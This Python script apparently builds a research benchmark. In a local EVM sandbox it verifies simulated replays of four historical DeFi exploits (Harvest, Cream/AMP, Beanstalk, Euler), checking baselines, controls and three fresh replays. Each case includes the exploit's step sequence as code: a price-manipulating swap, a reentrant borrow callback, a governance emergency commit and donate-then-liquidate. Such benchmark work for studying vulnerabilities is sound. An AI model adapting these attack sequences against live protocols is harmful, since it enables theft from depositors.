"""Step 3b: Verify clean_setup, normal_behavior, negative_control, reference_effect, and 3x replays."""
from __future__ import annotations

import json
import sys
from pathlib import Path
from tempfile import gettempdir
from typing import Any

ROOT = Path(__file__).resolve().parents[2]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

import boa
import boa.interpret
from eth_abi import encode
from eth_utils import function_signature_to_4byte_selector as selector

from core.dynamic.fuzzer import SEL_ACT, SEL_REENTRY, ZERO, baseline_check
from core.dynamic.world import E18, MAX_UINT
from rq3.realworld.harnesses import build_realworld_world

REGISTRY_PATH = Path(__file__).with_name("candidate_incidents_v1.json")
EVIDENCE_DIR = Path(__file__).with_name("evidence")
boa.interpret.set_cache_dir(str(Path(gettempdir()) / "blockchain-titanoboa-cache"))


def _verify_clean_setup(case_id: str) -> dict[str, Any]:
    with boa.env.anchor():
        w1 = build_realworld_world(case_id)
        b1 = baseline_check(w1)
        snap1 = (w1.target.address, w1.holdings(w1.attacker_accounts), w1.holdings(w1.victims))
    with boa.env.anchor():
        w2 = build_realworld_world(case_id)
        b2 = baseline_check(w2)
        snap2 = (w2.target.address, w2.holdings(w2.attacker_accounts), w2.holdings(w2.victims))
    ok = (not b1.o1 and not b1.o2 and not b2.o1 and not b2.o2 and snap1 == snap2)
    return {"passed": ok}


def _verify_harvest_gates() -> dict[str, Any]:
    cid = "harvest-2020-10"
    clean = _verify_clean_setup(cid)

    # normal_behavior + negative_control: deposit and withdraw without pool perturbation
    with boa.env.anchor():
        w = build_realworld_world(cid)
        user = w.actors["sybil"]
        usdc = w.tokens["USDC"].contract
        before = usdc.balanceOf(user)
        with boa.env.prank(user):
            w.target.deposit(100_000 * E18)
            w.target.withdraw(w.target.shares(user))
        after = usdc.balanceOf(user)
        normal_ok = after >= before - E18  # rounding dust <= 1 token
        neg_ok = (after <= before + E18) and (not baseline_check(w).o2)

    def _run_ref() -> tuple[bool, int]:
        with boa.env.anchor():
            w = build_realworld_world(cid)
            att = w.actors["attacker"]
            usdc = w.tokens["USDC"].contract
            usdt = w.tokens["USDT"].contract
            before_val = w.value(w.holdings([att]))
            with boa.env.prank(att):
                # 1. Swap USDC -> USDT in Curve yPool to depress vault share valuation
                w.target.swap_curve(False, 20_000_000 * E18)
                # 2. Deposit USDC at depressed share valuation
                w.target.deposit(10_000_000 * E18)
                # 3. Swap USDT -> USDC back to restore valuation & withdraw inflated claim
                w.target.swap_curve(True, 20_000_000 * E18)
                w.target.withdraw(w.target.shares(att))
            after_val = w.value(w.holdings([att]))
            profit = after_val - before_val
            return profit > 0, profit

    ref_ok, ref_profit = _run_ref()
    replays = [_run_ref()[0] for _ in range(3)]
    return {
        "case_id": cid,
        "clean_setup": clean,
        "normal_behavior": {"passed": normal_ok},
        "negative_control": {"passed": neg_ok},
        "reference_effect": {"passed": ref_ok, "profit_wei": str(ref_profit)},
        "three_fresh_replays": {"passed": all(replays), "attempts_passed": sum(replays), "attempts_total": 3},
    }


def _verify_cream_gates() -> dict[str, Any]:
    cid = "cream-amp-2021-08"
    clean = _verify_clean_setup(cid)

    # normal_behavior: borrow once within 50% LTV without callback -> debt recorded once
    with boa.env.anchor():
        w = build_realworld_world(cid)
        user = w.actors["sybil"]
        boa.env.set_balance(user, 20 * E18)
        with boa.env.prank(user):
            w.target.supplyCollateral(value=10 * E18)
            w.target.borrow(4_000 * E18, False)
        normal_ok = w.target.borrows(user) == 4_000 * E18

    # negative_control: second borrow without callback reverts (cannot exceed 5_000 * E18 max borrow)
    with boa.env.anchor():
        w = build_realworld_world(cid)
        user = w.actors["sybil"]
        boa.env.set_balance(user, 20 * E18)
        reverted = False
        with boa.env.prank(user):
            w.target.supplyCollateral(value=10 * E18)
            w.target.borrow(3_000 * E18, False)
            try:
                w.target.borrow(3_000 * E18, False)
            except Exception:  # noqa: BLE001
                reverted = True
        neg_ok = reverted and (w.target.borrows(user) <= 5_000 * E18)

    # reference_effect: callback reentrancy before debt accounting update creates undercollateralized debt
    def _run_ref() -> tuple[bool, int]:
        with boa.env.anchor():
            w = build_realworld_world(cid)
            agent = w.actors["agent"]
            att = w.actors["attacker"]
            supply_data = selector("supplyCollateral()")
            borrow_cb = selector("borrow(uint256,bool)") + encode(["uint256", "bool"], [4_000 * E18, True])
            borrow_inner = selector("borrow(uint256,bool)") + encode(["uint256", "bool"], [4_000 * E18, False])

            boa.env.execute_code(
                agent, sender=att, data=SEL_ACT + encode(["address", "bytes", "uint256"], [w.target.address, supply_data, 10 * E18])
            )
            boa.env.execute_code(
                agent, sender=att, data=SEL_REENTRY + encode(["address", "bytes", "uint256"], [w.target.address, borrow_inner, 1])
            )
            boa.env.execute_code(
                agent, sender=att, data=SEL_ACT + encode(["address", "bytes", "uint256"], [w.target.address, borrow_cb, 0])
            )
            boa.env.execute_code(
                agent, sender=att, data=SEL_REENTRY + encode(["address", "bytes", "uint256"], [ZERO, b"", 0])
            )
            debt = int(w.target.borrows(agent))
            max_allowed = 5_000 * E18
            return debt > max_allowed, debt

    ref_ok, ref_debt = _run_ref()
    replays = [_run_ref()[0] for _ in range(3)]
    return {
        "case_id": cid,
        "clean_setup": clean,
        "normal_behavior": {"passed": normal_ok},
        "negative_control": {"passed": neg_ok},
        "reference_effect": {"passed": ref_ok, "agent_debt_wei": str(ref_debt)},
        "three_fresh_replays": {"passed": all(replays), "attempts_passed": sum(replays), "attempts_total": 3},
    }


def _verify_beanstalk_gates() -> dict[str, Any]:
    cid = "beanstalk-2022-04"
    clean = _verify_clean_setup(cid)

    # normal_behavior + negative_control: minority stalk (<67%) cannot pass emergencyCommit
    with boa.env.anchor():
        w = build_realworld_world(cid)
        user = w.actors["sybil"]
        reverted = False
        with boa.env.prank(user):
            w.target.deposit(100_000 * E18)
            bip = w.target.propose(user, 500_000 * E18)
            w.target.vote(bip)
            try:
                w.target.emergencyCommit(bip)
            except Exception:  # noqa: BLE001
                reverted = True
        normal_ok = reverted and (not w.target.bip_executed(bip))
        neg_ok = normal_ok

    def _run_ref() -> tuple[bool, int]:
        with boa.env.anchor():
            w = build_realworld_world(cid)
            att = w.actors["attacker"]
            before = w.value(w.holdings([att]))
            with boa.env.prank(att):
                w.target.deposit(3_000_000 * E18)
                bip = w.target.propose(att, 1_000_000 * E18)
                w.target.vote(bip)
                w.target.emergencyCommit(bip)
                w.target.withdraw(3_000_000 * E18)
            after = w.value(w.holdings([att]))
            profit = after - before
            return profit > 0 and bool(w.target.bip_executed(bip)), profit

    ref_ok, ref_profit = _run_ref()
    replays = [_run_ref()[0] for _ in range(3)]
    return {
        "case_id": cid,
        "clean_setup": clean,
        "normal_behavior": {"passed": normal_ok},
        "negative_control": {"passed": neg_ok},
        "reference_effect": {"passed": ref_ok, "profit_wei": str(ref_profit)},
        "three_fresh_replays": {"passed": all(replays), "attempts_passed": sum(replays), "attempts_total": 3},
    }


def _verify_euler_gates() -> dict[str, Any]:
    cid = "euler-v1-2023-03"
    clean = _verify_clean_setup(cid)

    # normal_behavior + negative_control: healthy leveraged borrow cannot be liquidated
    with boa.env.anchor():
        w = build_realworld_world(cid)
        att = w.actors["attacker"]
        syb = w.actors["sybil"]
        with boa.env.prank(att):
            w.target.deposit(1_000_000 * E18)
            w.target.mintBorrow(2_000_000 * E18)
        reverted = False
        with boa.env.prank(syb):
            try:
                w.target.liquidate(att, 1_000_000 * E18)
            except Exception:  # noqa: BLE001
                reverted = True
        normal_ok = reverted and int(w.target.d_bal(att)) == 2_000_000 * E18
        neg_ok = normal_ok

    def _run_ref() -> tuple[bool, int]:
        with boa.env.anchor():
            w = build_realworld_world(cid)
            att = w.actors["attacker"]
            syb = w.actors["sybil"]
            before = w.value(w.holdings([att, syb]))
            with boa.env.prank(att):
                w.target.deposit(5_000_000 * E18)
                w.target.mintBorrow(5_000_000 * E18)
                w.target.donateToReserves(8_000_000 * E18)
            with boa.env.prank(syb):
                w.target.deposit(8_000_000 * E18)
                w.target.liquidate(att, 5_000_000 * E18)
                # Withdraw net healthy eDAI from liquidator
                w.target.withdraw(w.target.e_bal(syb) // 4)
            after = w.value(w.holdings([att, syb]))
            # Also check victim / depositor insolvency (reserves/bad debt)
            profit = after - before
            return (int(w.target.reserves()) > 0 and int(w.target.d_bal(att)) == 0), profit

    ref_ok, ref_profit = _run_ref()
    replays = [_run_ref()[0] for _ in range(3)]
    return {
        "case_id": cid,
        "clean_setup": clean,
        "normal_behavior": {"passed": normal_ok},
        "negative_control": {"passed": neg_ok},
        "reference_effect": {"passed": ref_ok, "profit_wei": str(ref_profit)},
        "three_fresh_replays": {"passed": all(replays), "attempts_passed": sum(replays), "attempts_total": 3},
    }


def main() -> int:
    registry = json.loads(REGISTRY_PATH.read_text(encoding="utf-8"))
    EVIDENCE_DIR.mkdir(parents=True, exist_ok=True)
    runners = {
        "harvest-2020-10": _verify_harvest_gates,
        "cream-amp-2021-08": _verify_cream_gates,
        "beanstalk-2022-04": _verify_beanstalk_gates,
        "euler-v1-2023-03": _verify_euler_gates,
    }

    for case in registry["candidates"]:
        cid = case["id"]
        if cid not in runners:
            continue
        res = runners[cid]()
        ev_rel = f"rq3/realworld/evidence/{cid}_step3_verification.json"
        (ROOT / ev_rel).write_text(json.dumps(res, indent=2) + "\n", encoding="utf-8")
        gates = ("clean_setup", "normal_behavior", "negative_control", "reference_effect", "three_fresh_replays")
        case["verification"] = {
            g: {"passed": bool(res[g]["passed"]), "evidence_ref": ev_rel} for g in gates
        }
        all_passed = all(bool(res[g]["passed"]) for g in gates)
        if all_passed and case.get("deployment_bytecode_match", {}).get("verified"):
            case["admission_status"] = "admitted"
        print(f"{cid}: " + ", ".join(f"{g}={res[g]['passed']}" for g in gates))

    REGISTRY_PATH.write_text(json.dumps(registry, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    print(f"Updated {REGISTRY_PATH}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
